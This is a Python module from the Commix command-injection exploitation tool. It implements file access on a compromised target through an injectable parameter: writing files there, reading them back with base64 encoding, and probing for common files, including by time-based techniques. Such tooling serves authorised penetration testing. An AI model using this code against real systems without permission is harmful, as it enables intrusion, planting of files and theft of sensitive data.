#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2026 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import os
from src.core.parse import cmdline as menu
from src.utils import settings
from src.utils import session_handler
from src.core.controller import checks
from src.core.controller import execution
from src.thirdparty.six.moves import urllib as _urllib

"""
Write to a file on the target host.
"""
def file_write(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):
  fresh_time = False
  results_based_injector = False
  file_to_write, dest_to_write, content = checks.check_file_to_write()
  if settings.TARGET_OS == settings.OS.WINDOWS:
    if technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
      injector = execution.select_injector(technique)
    else:
      injector = execution.select_injector(settings.INJECTION_TECHNIQUE.RESULTS_BASED)
      results_based_injector = True
      if settings.TIME_RELATED_ATTACK:
        whitespace = settings.WHITESPACES[0]
        fresh_time = True
    fire = execution.make_simple_execute_cmd(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE, results_based_injector=results_based_injector)
    fname, tmp_fname, cmd = checks.find_filename(dest_to_write, content)
    fire(cmd)
    cmd = checks.win_decode_b64_enc(fname, tmp_fname)
    fire(cmd)
    cmd = checks.delete_tmp(tmp_fname)
    shell = fire(cmd)
  else:
    injector = execution.select_injector(technique)
    fire = execution.make_simple_execute_cmd(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE)
    cmd = checks.write_content(content, dest_to_write)
    if settings.TIME_RELATED_ATTACK:
      cmd = cmd + _urllib.parse.quote(separator) + settings.FILE_READ + dest_to_write
    elif technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
      cmd = cmd + settings.SINGLE_WHITESPACE + settings.COMMENT
    shell = fire(cmd)
  cmd = checks.check_file_size(dest_to_write)
  if settings.TIME_RELATED_ATTACK:
    # Whether the file arrived is asked either way. Verbosity decides whether a blank line is
    # printed first, not whether the check runs - reported unverified, a write that succeeded was
    # announced as missing, and one that failed as present.
    if settings.VERBOSITY_LEVEL == 0 and not fresh_time:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    shell = fire(cmd)
  else:
    if checks.using_backticks():
      cmd = checks.remove_command_substitution(cmd)
    shell = fire(cmd)
  if settings.TIME_RELATED_ATTACK:
    if settings.VERBOSITY_LEVEL == 0:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  written = checks.file_write_status(shell, dest_to_write, os.path.getsize(file_to_write))
  # Done right away, not deferred to quit() - 'fire' reads live technique state that moves on as
  # the run keeps probing, so replaying it later is replaying it under the wrong technique.
  if written and menu.options.cleanup:
    checks.cleanup_remote_file(fire, dest_to_write)

"""
Read a file from the target host.
"""
def file_read(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):
  injector = execution.select_injector(technique)
  cmd, file_to_read = checks.file_content_to_read()
  execute_cmd = execution.make_execute_cmd(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE)
  needs_fresh = not checks.usable_stored_cmd(session_handler.export_stored_cmd(url, cmd, vuln_parameter)) or menu.options.ignore_session
  if needs_fresh and settings.TIME_RELATED_ATTACK and technique in (settings.INJECTION_TECHNIQUE.TIME_BASED, settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED) and \
     not checks.file_readable(separator, timesec, http_request_method, url, vuln_parameter, whitespace, prefix, suffix, url_time_response, file_to_read, technique):
    shell, fresh = "", False
  else:
    # Asked for as base64 first, and read plainly only where the target cannot produce it. What a
    # page does to a command's output - runs of whitespace folded into one, every newline among
    # them - leaves a file that cannot be put back together; the encoded form has none of those
    # characters in it, so the bytes arrive as they are on disk.
    shell, fresh = checks.file_read_encoded(execute_cmd, file_to_read, technique)
    if shell is None:
      shell, fresh = execute_cmd(cmd)
  if settings.TIME_RELATED_ATTACK:
    if settings.VERBOSITY_LEVEL == 0 and fresh and len(shell) != 0:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  checks.file_read_status(shell, file_to_read, filename)

"""
Check for the '--common-files' wordlist on the target host, one path at a time.
"""
def common_files(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):
  candidates = checks.common_files_candidates()
  if not candidates:
    return
  info_msg = "Checking for " + str(len(candidates)) + " common file" + ('s', '')[len(candidates) == 1] + " on the target."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  injector = execution.select_injector(technique)
  execute_cmd = execution.make_execute_cmd(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE)
  found = []
  for path in candidates:
    # The same cheap pre-check '--file-read' uses under a timed technique - skipping the full
    # extraction for a path that is not even there, rather than paying for one per candidate.
    if settings.TIME_RELATED_ATTACK and technique in (settings.INJECTION_TECHNIQUE.TIME_BASED, settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED) and \
       not checks.file_readable(separator, timesec, http_request_method, url, vuln_parameter, whitespace, prefix, suffix, url_time_response, path, technique):
      continue
    shell, fresh = execute_cmd(checks.check_file(path))
    if checks.path_exists_on_target(shell):
      found.append(path)
  checks.print_common_files(found, filename)

"""
Check the defined options
"""
def do_check(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):
  if menu.options.file_write:
    file_write(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
    settings.FILE_ACCESS_DONE = True

  if menu.options.file_read:
    file_read(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
    settings.FILE_ACCESS_DONE = True

  if menu.options.common_files:
    common_files(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
    settings.FILE_ACCESS_DONE = True

"""
Check stored session
"""
def stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):
  # Target-wide - run once, on the first successful technique.
  if not settings.FILE_ACCESS_DONE and menu.file_access_options():
    do_check(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)

# eof
